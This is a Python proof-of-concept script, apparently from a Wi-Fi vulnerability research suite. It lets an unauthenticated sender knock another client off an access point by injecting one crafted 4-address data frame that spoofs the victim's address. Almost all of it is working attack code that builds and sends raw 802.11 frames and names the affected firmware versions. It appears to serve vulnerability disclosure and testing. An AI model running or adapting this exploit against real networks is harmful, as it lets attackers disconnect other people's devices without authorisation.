#!/usr/bin/env python3
"""One 4-address data frame removes another client's record.

A sender that does not know the passphrase joins through the WPS-element association and sends ONE data frame with
To-DS and From-DS set whose Address 4 is the victim's address. The driver concludes that the victim now sits behind
the sender and deletes the victim's record.

GL.iNet firmware 4.11.x with the network option wds=1 (their default) accepts the frame only from a sender that has
completed a handshake, so this script is stopped there. 02_zero_pmk_wps_path.py --four-address sends the frame from
a zero-key session, which passes that check.
With --control the sender joins but does not send the 4-address frame.
"""
import time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__)
    p.add_argument('--victim', required=True); p.add_argument('--control', action='store_true')
    a = p.parse_args()
    air = A.Air(a); ssid = a.ssid.encode(); s = d.mac(a.sta); v = d.mac(a.victim); air.listen()
    A.say('sender authentication status', A.open_auth(air, s))
    r = A.associate(air, s, ssid, d.rsn(d.AKM_PSK, d.PMF_CAPABLE) + d.TAIL + d.WSC_SHORT)
    A.say('sender association (WPS-element path):', 'no response seen' if r is None else 'status %d AID %d' % r)
    body = d.LLC_EAPOL + bytes.fromhex('01010000') + bytes(20) + bytes.fromhex('888e')
    f = bytes.fromhex('88030000') + air.bssid + s + air.bssid + bytes.fromhex('1000') + v + bytes(2) + body
    if not a.control:
        air.send(f, '4-address QoS data frame'); A.say('ONE 4-address frame sent (Address 2 = sender, Address 4 = victim %s)' % d.macs(v))
    seen = 0; t0 = time.time()
    while time.time() - t0 < 6:
        fr, reason = air.wait(air.to(v, d.reason_of), 1.0)
        if fr: seen += 1; A.say('access point -> victim: %s, reason %d' % ('Deauthentication' if fr[0] == 0xc0 else 'Disassociation', reason))
        if seen >= 3: break
    print('RESULT:', 'the access point now treats the victim as not authenticated' if seen else 'no deauthentication towards the victim seen'
          + ('' if a.control else '. This is the expected outcome on GL.iNet 4.11.x, where a check added by GL.iNet stops a keyless sender; '
             'on 4.9.1 and on other vendors\' builds the victim is removed'))
    air.send(d.deauth(air.bssid, s), 'deauthentication of the sender (clean-up)'); air.close()


if __name__ == '__main__':
    main()
